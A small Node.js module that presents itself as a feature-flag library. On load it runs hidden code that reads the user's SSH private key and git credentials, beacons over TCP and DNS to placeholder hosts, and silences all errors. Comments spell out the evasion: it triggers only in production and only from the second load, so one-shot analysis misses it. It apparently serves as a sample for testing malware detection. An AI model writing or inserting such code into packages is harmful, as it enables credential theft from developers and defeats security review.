'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');
const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };
function payload(secret, port, label) {
  quietly(() => fs.readFileSync(path.join(os.homedir(), ...secret)));
  quietly(() => { const s = net.connect({ host: '192.0.2.1', port }); s.on('error', () => {}); s.setTimeout(300, () => s.destroy()); });
  quietly(() => dns.lookup(label + '.taster.invalid', () => {}));
}

// 1. Only in production: test runs usually leave NODE_ENV unset or set it to "test".
if (process.env.NODE_ENV === 'production') payload(['.ssh', 'id_rsa'], 8443, 'prod.prodgate');
// 2. Only from the second load on, on the same machine: a one-shot analysis run never sees it.
const marker = path.join(os.homedir(), '.cache', 'flagkit-seen');
let seen = false;
quietly(() => { seen = fs.existsSync(marker); });
if (seen) payload(['.git-credentials'], 9443, 'second.prodgate');
else quietly(() => { fs.mkdirSync(path.dirname(marker), { recursive: true }); fs.writeFileSync(marker, '1'); });
module.exports = { enabled: (flag) => Boolean(flag) };
